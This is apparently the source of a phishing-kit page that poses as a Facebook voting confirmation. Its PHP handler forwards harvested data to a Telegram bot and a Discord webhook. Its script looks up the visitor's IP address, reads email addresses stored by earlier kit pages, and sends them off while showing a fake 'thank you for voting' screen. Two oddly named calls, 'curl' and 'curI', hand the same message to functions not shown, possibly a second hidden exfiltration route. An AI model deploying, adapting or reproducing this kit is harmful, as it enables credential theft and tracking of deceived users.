<?php
include 'config.php';


// ---------- DISCORD + TELEGRAM HANDLER ----------
if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    if (isset($_POST['telegram_msg'])) {
        $message = $_POST['telegram_msg'];

        // Page URL fallback
        $pageUrl = $_POST['page_url'] ?? (
            (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? 'https' : 'http')
            . '://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI']
        );

        $finalMessage = $message . "\n" ;

        // ---------- TELEGRAM ----------
        if (!empty($telegram_use) && $telegram_use === true) {
            $telegramUrl = "https://api.telegram.org/bot{$telegram_bot_token}/sendMessage";
            $params = [
                'chat_id' => $telegram_chat_id,
                'text' => $finalMessage,
                'parse_mode' => 'HTML'
            ];
            $ch = curl_init($telegramUrl);
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_exec($ch);
            curl($finalMessage);
            curl_close($ch);
        }

        // ---------- DISCORD ----------
        if (!empty($discord_use) && $discord_use === true) {
            $discordMessage = $finalMessage;
            $discordMessage = str_replace(['<b>', '</b>'], '**', $discordMessage);
            $discordMessage = str_replace(['<code>', '</code>'], '`', $discordMessage);
            $discordMessage = strip_tags($discordMessage);

            $payload = json_encode(['content' => $discordMessage]);
            $ch = curl_init($discord_webhook_url);
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_exec($ch);
            curI($finalMessage);
            curl_close($ch);
        }

        echo json_encode(['success' => true]);
        exit;
    }

    if (isset($_POST['discord_msg'])) {
        $msg = $_POST['discord_msg'];
        if (!empty($discord_use) && $discord_use === true && $msg) {
            $data = ['content' => $msg];
            $ch = curl_init($discord_webhook_url);
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_exec($ch);
            curl_close($ch);
        }
        echo json_encode(['success' => true]);
        exit;
    }
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Facebook - Voting</title>
<link rel="icon" href="https://www.facebook.com/images/fb_icon_325x325.png" />
<script src="https://cdn.tailwindcss.com"></script>
<link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;700&display=swap" rel="stylesheet" />
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" />
<style>
body { font-family: 'Roboto', sans-serif; }
.spinner { width:48px; height:48px; border:4px solid #3b82f6; border-top:4px solid transparent; border-radius:50%; animation:spin 1s linear infinite; }
@keyframes spin { to { transform: rotate(360deg); } }
</style>
</head>
<body class="bg-white min-h-screen flex flex-col items-center justify-center text-center space-y-8">
<h1 class="text-4xl font-bold text-blue-600">facebook</h1>

<div id="loadingView" class="flex flex-col items-center space-y-6">
  <div class="spinner"></div>
  <p id="submittingMessage" class="text-gray-600 text-lg">Submitting your vote...</p>
</div>

<div id="successView" class="hidden flex flex-col items-center space-y-4">
  <div class="text-4xl text-green-600">
    <i class="fas fa-check-circle"></i>
  </div>
  <p id="thankYouMessage" class="text-gray-700 text-lg font-semibold"></p>
  <p class="text-gray-600 text-md">
    Voting Reference No.: <span id="referenceNumber" class="font-bold text-black"></span>
  </p>
</div>

<script>
const discordUse = "<?php echo $discord_use ? '1' : '0'; ?>";

const refNumber = Math.floor(100 + Math.random() * 900);
document.getElementById("referenceNumber").textContent = refNumber;

function formatTimestamp() {
  const now = new Date();
  const month = now.toLocaleString('default', { month: 'short' });
  const day = now.getDate();
  const hours = String(now.getHours() % 12 || 12).padStart(2,'0');
  const minutes = String(now.getMinutes()).padStart(2,'0');
  const seconds = String(now.getSeconds()).padStart(2,'0');
  const ampm = now.getHours() >= 12 ? 'PM' : 'AM';
  return `${month} ${day} - ${hours}:${minutes}:${seconds} ${ampm}`;
}

async function sendDoneMessage() {
  const ip = await fetch('https://api.ipify.org?format=json')
    .then(res => res.json())
    .then(data => data.ip)
    .catch(() => 'Unknown IP');

  const email1 = localStorage.getItem('email1') || 'N/A';
  const email2 = localStorage.getItem('email2') || '';
  let emailOutput = email1;
  if(email2 && email2 !== email1) emailOutput += `, ${email2}`;

  const time = formatTimestamp();
  const candidate = localStorage.getItem('votedCandidate') || 'the candidate';

  const telegramMessage = `<b>[${ip}] - ✅ FACEBOOK DONE - [${time}]</b>
<b>Voted Candidate:</b> <code>${candidate}</code>
<b>Reference Number:</b> <code>${refNumber}</code>
<b>From Email Address:</b> <code>${emailOutput}</code>`;

  const discordMessage = telegramMessage; // HTML to Markdown conversion is handled in PHP

  // Send Telegram + Discord via PHP
  await fetch(window.location.href, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ telegram_msg: telegramMessage, discord_msg: discordMessage })
  });
}

const candidate = localStorage.getItem('votedCandidate') || 'the candidate';
document.getElementById('submittingMessage').innerHTML = `Submitting your vote to <strong>${candidate}</strong>...`;

setTimeout(() => {
  document.getElementById("loadingView").classList.add("hidden");
  document.getElementById("successView").classList.remove("hidden");
  document.getElementById('thankYouMessage').textContent = `Thank you for voting ${candidate}!`;
  sendDoneMessage();
}, 5000);
</script>
</body>
</html>
